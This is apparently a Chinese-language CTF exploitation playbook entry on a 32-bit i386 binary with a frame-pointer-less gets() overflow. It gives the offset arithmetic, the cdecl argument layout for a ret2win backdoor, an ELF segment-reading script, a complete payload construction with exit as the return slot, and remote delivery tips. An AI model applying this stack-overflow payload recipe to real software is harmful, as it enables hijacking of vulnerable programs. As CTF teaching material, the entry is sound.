---
id: i386-frameless-gets-ret2win-stack-args
name: i386 无帧指针 gets 溢出：偏移 = sub esp 值 − 缓冲区偏移，返回地址后紧跟 cdecl 参数
description: 32 位 i386 ELF ret2win/cdecl：main 省略 push ebp 时偏移不能套 x86_64 的「缓冲区+8」公式；后门函数校验的常量参数按 cdecl 放在返回地址之后（函数地址互为返回地址），并用 exit 兜底刷新 stdout。
tags: [pwn, harvested]
stage: search
domain: [pwn]
phase: expert
source: harvested
imported_at: 2026-12-03
---

# i386 无帧指针 gets 溢出：偏移 = sub esp 值 − 缓冲区偏移，返回地址后紧跟 cdecl 参数

## 触发信号
- `file` 报 `ELF 32-bit LSB executable, Intel 80386, statically linked, not stripped`；`nm` 直接给出 `main` 与一个可疑后门（如 `get_flag`）的地址。
- `main` 反汇编**没有** `push ebp; mov ebp,esp`（帧指针省略，`-fomit-frame-pointer` 编译），只有：
  ```
  sub esp,0x3c
  mov dword ptr [esp], <prompt>   ; printf
  call printf
  lea eax,[esp+0x4]
  mov dword ptr [esp],eax         ; gets(buf)
  call gets
  xor eax,eax
  add esp,0x3c
  ret
  ```
- 后门函数开头是 `push esi; sub esp,8` 之后立刻 `cmp dword ptr [esp+16], <imm>` / `cmp dword ptr [esp+20], <imm>`，两个都相等才继续 `fopen`/`system`。
- 团队按 x86_64 习惯算「缓冲区大小 + 8（saved rbp）」得到 60，投递后远程 `dumped core`。

## 步骤
1. **偏移从 `sub esp,N` 与 `lea` 直接算，不要套 64 位公式**：
   - `sub esp,0x3c` → 帧基址 `esp`，返回地址在 `esp+0x3c`；
   - `lea eax,[esp+0x4]` → 缓冲区起点 `esp+0x4`；
   - **偏移 = 0x3c − 0x4 = 56**。没有 saved ebp 要跨，所以不加 4/8。
   自检：`payload[56:60]` 解包必须等于后门地址。
2. **确认后门参数个数与位置**：`push esi; sub esp,8` 之后 `[esp+16]` = 调用者栈上的 arg1、`[esp+20]` = arg2（`push esi` 4 字节 + `sub esp,8` 8 字节 + 返回地址 4 字节 = 16）。所以 cdecl 布局是：
   ```
   [返回地址槽] = 后门地址
   [后门地址+4] = 后门返回地址（见步骤 4）
   [后门地址+8] = arg1
   [后门地址+12] = arg2
   ```
3. **常量按小端 4 字节打包**，别用十进制字符串：`struct.pack('<I', 814536271)` = `4f d6 8c 30`。同时用 program header 把 `.rodata` 里的字符串地址读出来验证语义（`p_offset/p_vaddr` 换算，别假设 `vaddr-0x8048000`）：
   ```python
   import struct
   d=open('attachment.bin','rb').read()
   e_phoff=struct.unpack_from('<I',d,28)[0]; e_phentsize=struct.unpack_from('<H',d,42)[0]; e_phnum=struct.unpack_from('<H',d,44)[0]
   segs=[struct.unpack_from('<IIIIIIII',d,e_phoff+i*e_phentsize) for i in range(e_phnum)]
   def rd(v,n=32):
       for t,off,va,pa,fs,ms,fl,al in segs:
           if t==1 and va<=v<va+fs: return d[off+(v-va):off+(v-va)+n]
   print(rd(0x80bc388))   # b'flag.txt\0...'  ← fopen 的路径
   print(rd(0x80cdd68))   # b'rt\0...'        ← fopen 的 mode
   ```
4. **后门返回地址填 `exit`（不是随便一个地址）**：后门打印完 flag 后 `ret`，若返回地址无效会立刻 SIGSEGV，stdout 缓冲来不及 flush，远程只看到 `dumped core`、拿不到 flag。填 `exit`（`nm` 里 `T exit`）让进程正常退出并刷新缓冲区。
5. **最终 payload（72 字节，无 `\n`/`\r`，可安全 sendline）**：
   ```python
   p32=lambda x: struct.pack('<I',x)
   payload = b'A'*56 + p32(win) + p32(exit_addr) + p32(arg1) + p32(arg2)
   assert len(payload)==72 and b'\n' not in payload
   ```
6. **远程投递**：`send_input(hex=payload.hex())`。若目标不打印提示文案，**不要**先 `recvuntil` 等 banner（会卡住），直接发 payload。

## 证据
- `main`：`sub esp,0x3c` / `lea eax,[esp+0x4]` / `call gets` / `add esp,0x3c` / `ret`，无 `push ebp` → 偏移 56。
- 后门：`push esi; sub esp,8; cmp dword ptr [esp+16],814536271; cmp dword ptr [esp+20],425138641` → 两个栈参数。
- 段映射读出 `0x80bc388 = "flag.txt"`、`0x80cdd68 = "rt"`，与 `mov [esp+4],0x80cdd68; mov [esp],0x80bc388; call fopen` 一致。
- 实测：偏移 60（多算 4 字节 saved ebp）→ `dumped core`；偏移 56 + `win + exit + arg1 + arg2` → 远程直接回显 flag。
- 反证：偏移 56 但返回地址槽后直接放 arg1（漏掉 exit 槽）→ 参数错位，同样崩溃。

## 坑
- **别套 x86_64 的「缓冲区 + 8」**：i386 且省略帧指针时没有 saved ebp，偏移就是 `sub esp` 值减缓冲区偏移；多算 4 字节会把返回地址写偏，表现为「地址看着对但一投就 core」。
- **别把参数放在返回地址之前**：cdecl 参数在返回地址**之后**（更高地址），顺序是 `ret_addr, backdoor_ret, arg1, arg2`。漏掉 `backdoor_ret` 槽会让 arg1 落到返回地址位置。
- **别用十进制字符串当参数**：`gets` 读原始字节，`b'814536271'` 是 9 个 ASCII 字符，`cmp dword ptr [esp+16], 814536271` 必然不等。
- **别省掉 `exit`**：这是本题最容易误判成「偏移错」的点——崩溃发生在后门**返回时**，不是进入时；看到 `dumped core` 先检查返回地址槽是不是有效地址。
- **`objdump -d` 全量输出会被截断**：用 `--start-address/--stop-address` 定点 dump 目标函数，别因为截断就转去猜。
- **远程可能不打印提示文案**：本地 `process()` 能看到 `Qual a palavrinha magica?`，靶机上可能没有；`recvuntil` 会一直等而超时，直接 `sendline(payload)` 即可。
